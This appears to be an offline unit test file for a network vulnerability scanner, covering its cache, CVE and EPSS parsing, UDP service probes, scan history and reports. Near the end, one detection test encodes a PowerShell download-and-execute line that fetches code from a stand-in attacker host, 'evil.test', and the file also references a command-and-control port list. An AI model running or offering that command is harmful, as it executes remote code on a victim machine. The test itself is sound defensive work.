"""Offline unit tests: no network, no scanning. Run with:  py -m unittest discover -s tests -v"""
from __future__ import annotations

import base64
import json
import os
import shutil
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

TMP = tempfile.mkdtemp(prefix="vulnscan-test-")
os.environ["VULNSCAN_CACHE"] = TMP          # must be set before vulnscan.cache is imported

from vulnscan import cache, cve, history, hunt, report, targets, templates, udp, versions  # noqa: E402
from vulnscan.cache import FetchError  # noqa: E402
from vulnscan.models import CVE, HostResult, PortResult, Risk, Software  # noqa: E402


def tearDownModule():
    shutil.rmtree(TMP, ignore_errors=True)


class CacheTests(unittest.TestCase):
    def setUp(self):
        cache.reset_health()
        for f in Path(TMP).glob("*"):
            f.unlink()

    def _seed(self, url, data, age_s):
        p = cache._path(url, ".json")
        p.write_text(json.dumps(data), "utf-8")
        t = time.time() - age_s
        os.utime(p, (t, t))

    def test_fresh_cache_skips_network(self):
        self._seed("https://x.test/a", {"v": 1}, 10)
        with mock.patch.object(cache, "_download", side_effect=AssertionError("network used")):
            self.assertEqual(cache.fetch_json("https://x.test/a"), {"v": 1})

    def test_stale_copy_used_on_any_error_including_404(self):
        for code in (404, 403, 500, None):
            self._seed("https://x.test/b", {"v": "old"}, 10 * 86400)
            with mock.patch.object(cache, "_download", side_effect=FetchError("boom", code)):
                self.assertEqual(cache.fetch_json("https://x.test/b"), {"v": "old"})
        self.assertEqual(cache.health_problems()["x.test"]["state"], "stale")

    def test_invalid_answer_never_overwrites_good_cache(self):
        self._seed("https://x.test/c", [{"cycle": "1"}], 10 * 86400)
        with mock.patch.object(cache, "_download", return_value=b"<html>moved</html>"):
            self.assertEqual(cache.fetch_json("https://x.test/c"), [{"cycle": "1"}])
        with mock.patch.object(cache, "_download", return_value=b'{"unexpected": true}'):
            got = cache.fetch_json("https://x.test/c", validate=lambda d: isinstance(d, list))
        self.assertEqual(got, [{"cycle": "1"}])
        self.assertEqual(json.loads(cache._path("https://x.test/c", ".json").read_text()), [{"cycle": "1"}])

    def test_no_cache_failure_raises_and_marks_down(self):
        with mock.patch.object(cache, "_download", side_effect=FetchError("down", 503)):
            with self.assertRaises(FetchError):
                cache.fetch_json("https://y.test/d")
        self.assertEqual(cache.health_problems()["y.test"]["state"], "down")

    def test_404_without_cache_is_an_answer_not_an_outage(self):
        with mock.patch.object(cache, "_download", side_effect=FetchError("nf", 404)):
            with self.assertRaises(FetchError):
                cache.fetch_json("https://z.test/e")
        self.assertNotIn("z.test", cache.health_problems())

    def test_corrupt_cache_file_is_refetched(self):
        cache._path("https://x.test/f", ".json").write_text("{not json", "utf-8")
        with mock.patch.object(cache, "_download", return_value=b'{"ok": 1}'):
            self.assertEqual(cache.fetch_json("https://x.test/f"), {"ok": 1})

    def test_fetch_first_falls_back_to_mirror(self):
        def dl(url, *a, **k):
            if "primary" in url:
                raise FetchError("gone", 404)
            return b'{"vulnerabilities": []}'
        with mock.patch.object(cache, "_download", side_effect=dl):
            self.assertEqual(cache.fetch_first(["https://primary.test/k", "https://mirror.test/k"]),
                             {"vulnerabilities": []})

    def test_retries_transient_errors(self):
        import urllib.error
        calls = []

        def urlopen(req, timeout):
            calls.append(1)
            if len(calls) < 3:
                raise urllib.error.URLError("timeout")
            return mock.MagicMock(__enter__=lambda s: mock.Mock(read=lambda: b"[1]"), __exit__=lambda *a: None)
        with mock.patch("urllib.request.urlopen", side_effect=urlopen), mock.patch("time.sleep"):
            self.assertEqual(cache.fetch_json("https://r.test/x", retries=2), [1])
        self.assertEqual(len(calls), 3)


class DataFormatTests(unittest.TestCase):
    def test_endoflife_v1_to_v0(self):
        v1 = {"result": {"releases": [
            {"name": "1.31", "isEol": False, "eolFrom": None, "isLts": False, "latest": {"name": "1.31.11"}},
            {"name": "1.18", "isEol": True, "eolFrom": "2021-04-20", "latest": {"name": "1.18.0"}}]}}
        self.assertTrue(versions._valid_v1(v1))
        v0 = versions.v1_to_v0(v1)
        self.assertTrue(versions._valid_v0(v0))
        self.assertEqual(v0[0], {"cycle": "1.31", "eol": False, "latest": "1.31.11", "lts": False, "releaseDate": None})
        self.assertEqual(v0[1]["eol"], "2021-04-20")

    def test_validators_reject_garbage(self):
        self.assertFalse(versions._valid_v0({"error": "x"}))
        self.assertFalse(versions._valid_v0([]))
        self.assertFalse(cve._valid_kev({"vulnerabilities": []}))
        self.assertFalse(cve._valid_nvd({"message": "rate limited"}))
        self.assertTrue(cve._valid_nvd({"vulnerabilities": [], "totalResults": 0}))
        self.assertTrue(cve._valid_epss({"data": []}))

    def test_cvss_score_preference(self):
        metrics = {"cvssMetricV2": [{"cvssData": {"baseScore": 5.0}, "baseSeverity": "MEDIUM"}],
                   "cvssMetricV31": [{"cvssData": {"baseScore": 9.8, "baseSeverity": "CRITICAL"}}]}
        score, sev, ver = cve._score(metrics)
        self.assertEqual((score, sev), (9.8, "CRITICAL"))

    def test_epss_parsing_and_sorting(self):
        look = cve.CveLookup(offline=True)
        payload = {"data": [{"cve": "CVE-1", "epss": "0.9", "percentile": "0.99"}, {"cve": "CVE-2", "epss": "bad"}]}
        with mock.patch.object(cve, "fetch_json", return_value=payload):
            got = look.epss(["CVE-1", "CVE-2"])
        self.assertEqual(got, {"CVE-1": (0.9, 0.99)})

    def test_nvd_key_rejected_falls_back_without_key(self):
        look = cve.CveLookup(api_key="bad-key", quiet=True)
        seen = []

        def fake(url, headers=None, **kw):
            seen.append(headers)
            if headers:
                raise FetchError("forbidden", 403)
            return {"vulnerabilities": [], "totalResults": 0, "resultsPerPage": 0}
        with mock.patch.object(cve, "fetch_json", side_effect=fake), mock.patch("time.sleep"):
            look._query({"cpeName": "cpe:2.3:a:x:y:1:*:*:*:*:*:*:*"})
        self.assertIsNone(seen[-1])
        self.assertIn("rejected the API key", look.key_problem)


class TemplateAndPortTests(unittest.TestCase):
    def test_templates(self):
        self.assertEqual(templates.get(None).id, "basic")
        self.assertEqual(templates.get("nonsense").id, "basic")
        self.assertFalse(templates.get("quick").udp)
        self.assertTrue(templates.get("full").udp)

    def test_parse_ports(self):
        self.assertEqual(targets.parse_ports("none"), [])
        self.assertEqual(targets.parse_ports("22,80-82"), [22, 80, 81, 82])
        mixed = targets.parse_ports("top,c2,9999")
        self.assertIn(9999, mixed)
        self.assertIn(50050, mixed)
        self.assertEqual(len(mixed), len(set(mixed)))


class UdpTests(unittest.TestCase):
    def test_snmp_roundtrip(self):
        pkt = udp.snmp_get("public", 4242)
        self.assertEqual(pkt[0], 0x30)
        # Build a GetResponse by swapping the PDU tag (0xA0 -> 0xA2) and adding a value
        resp = pkt.replace(b"\x05\x00", udp._ber(0x04, b"Linux router 5.10")).replace(b"\xa0", b"\xa2", 1)
        resp = udp._ber(0x30, udp._ber_int(1) + udp._ber(0x04, b"public") + udp._ber(
            0xA2, udp._ber_int(4242) + udp._ber_int(0) + udp._ber_int(0) + udp._ber(
                0x30, udp._ber(0x30, udp._ber(0x06, udp.SYS_DESCR_OID) + udp._ber(0x04, b"Linux router 5.10")))))
        rid, descr = udp.parse_snmp(resp)
        self.assertEqual((rid, descr), (4242, "Linux router 5.10"))
        self.assertEqual(udp.parse_snmp(b"garbage"), (None, None))

    def test_dns_parse_and_open_resolver_on_public_ip_only(self):
        ids = {"dns_rec": 7, "dns_ver": 8, "snmp_public": 9, "snmp_private": 10}
        q = udp._dns_query(7, "example.com", 1, 1, rd=True)
        ans = bytearray(q)
        ans[2:4] = (0x8180).to_bytes(2, "big")          # response, RD+RA, rcode 0
        ans[6:8] = (1).to_bytes(2, "big")                # 1 answer
        ans += b"\xc0\x0c" + (1).to_bytes(2, "big") + (1).to_bytes(2, "big") + (60).to_bytes(4, "big") + \
            (4).to_bytes(2, "big") + bytes([93, 184, 216, 34])
        self.assertTrue(udp.parse_dns(bytes(ans))["ra"])
        pub = udp._interpret("8.8.4.4", [(53, bytes(ans))], ids)
        self.assertEqual(pub[0].risks[0].id, "dns-open-resolver")
        lan = udp._interpret("192.168.1.1", [(53, bytes(ans))], ids)
        self.assertEqual(lan[0].risks, [])               # every LAN router resolves: not a finding

    def test_interpret_snmp_private_and_memcached(self):
        ids = {"dns_rec": 1, "dns_ver": 2, "snmp_public": 3, "snmp_private": 4}
        resp = udp._ber(0x30, udp._ber_int(1) + udp._ber(0x04, b"private") + udp._ber(
            0xA2, udp._ber_int(4) + udp._ber_int(0) + udp._ber_int(0) + udp._ber(
                0x30, udp._ber(0x30, udp._ber(0x06, udp.SYS_DESCR_OID) + udp._ber(0x04, b"Printer")))))
        ports = udp._interpret("192.168.1.9", [(161, resp), (11211, b"\x00\x01\x00\x00\x00\x01\x00\x00STAT pid 1\r\n")], ids)
        by = {p.port: p for p in ports}
        self.assertEqual(by[161].protocol, "udp")
        self.assertEqual(by[161].risks[0].id, "snmp-private")
        self.assertEqual(by[11211].risks[0].id, "memcached-udp")


class HistoryTests(unittest.TestCase):
    def _host(self, ports):
        return HostResult("192.168.1.5", "192.168.1.5", ports=ports)

    def test_udp_ports_only_compared_when_both_scans_did_udp(self):
        old = history.snapshot([self._host([PortResult(22)])])
        new = history.snapshot([self._host([PortResult(22), PortResult(161, protocol="udp", service="snmp")])])
        self.assertIn("161/udp", new["192.168.1.5"]["ports"])
        self.assertEqual(history.diff(old, new, [22], [22], udp=False), [])
        ch = history.diff(old, new, [22], [22], udp=True)
        self.assertEqual([c.kind for c in ch], ["port-opened"])

    def test_record_and_compare(self):
        h = [self._host([PortResult(22)])]
        first = history.record(["10.9.9.9"], "basic", "top", h, {})
        self.assertIsNone(first["previous"])
        second = history.record(["10.9.9.9"], "basic", "top", h, {})
        self.assertEqual(second["changes"], [])


class ReportTests(unittest.TestCase):
    def test_health_lines_and_markdown(self):
        probs = {"NVD (CVEs)": {"state": "stale", "error": "HTTP 503", "age_days": 9.0},
                 "CISA KEV": {"state": "down", "error": "timeout", "age_days": None}}
        lines = report.health_lines(probs, ["UDP checks step failed"])
        self.assertEqual(len(lines), 3)
        self.assertIn("9 day(s) old", " ".join(lines))
        md = report.render_markdown([], {"targets": ["x"], "data_health": probs})
        self.assertIn("Data warnings", md)

    def test_epss_raises_priority(self):
        sw = Software("Thing", "thing", "1.0", cves=[CVE("CVE-9", 6.5, "MEDIUM", "3.1", None, "d", epss=0.7)])
        h = HostResult("10.0.0.1", "10.0.0.1", ports=[PortResult(80, software=[sw])])
        pri = report.priorities([h])
        self.assertTrue(pri and pri[0][1] == "HIGH" and "likely to be exploited" in pri[0][3])
        self.assertEqual(report.epss_text(sw.cves[0]), "EPSS 70%")


class HuntTests(unittest.TestCase):
    def test_encoded_powershell_is_decoded(self):
        script = "IEX (New-Object Net.WebClient).DownloadString('http://evil.test/a')"
        enc = base64.b64encode(script.encode("utf-16-le")).decode()
        self.assertEqual(hunt._decode_ps(f"powershell -nop -enc {enc}"), script)
        self.assertTrue(hunt._ps_malicious(script))
        self.assertFalse(hunt._ps_malicious("Get-ChildItem C:\\ | Measure-Object"))


if __name__ == "__main__":
    unittest.main()
